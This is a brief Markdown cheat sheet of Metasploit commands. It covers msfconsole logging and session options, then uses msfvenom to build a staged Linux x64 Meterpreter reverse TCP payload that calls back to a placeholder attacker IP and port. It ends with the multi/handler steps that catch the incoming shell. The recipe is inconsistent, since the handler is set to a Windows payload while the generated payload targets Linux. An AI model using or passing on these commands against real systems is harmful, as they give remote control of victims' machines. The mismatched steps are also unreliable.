# msfconsole

* spool

  **Write console output into a file as well the screen**
    ```
    spool /tmp/console.log
    ```
* options

  **Displays global options or for one or more modules**
    ```
    set ConsoleLogging true
    set LogLevel 5
    set SessionLogging true
    set TimestampOutput true
    ```
* ExitOnSession

  **In this way you will be still in listening mode even if a closed meterpreter connection occurs.**
    ```
    set ExitOnSession false
    ```
# msfvenom

* linux_x64

  **Inject the mettle server payload (staged). Connect back to the attacker**
    ```
    msfvenom -p linux/x64/meterpreter/reverse_tcp lhost=[AttackerIP] lport=[AttackerPort] -f elf -o run.bin
    
    msf> use exploit/multi/handler 
    msf> set payload windows/x64/meterpreter/reverse_tcp
    msf> set LHOST [AttackerIP]
    msf> set LPORT [AttackerPort]
    msf> set ExitOnSession false
    msf> exploit -j -z
    ```
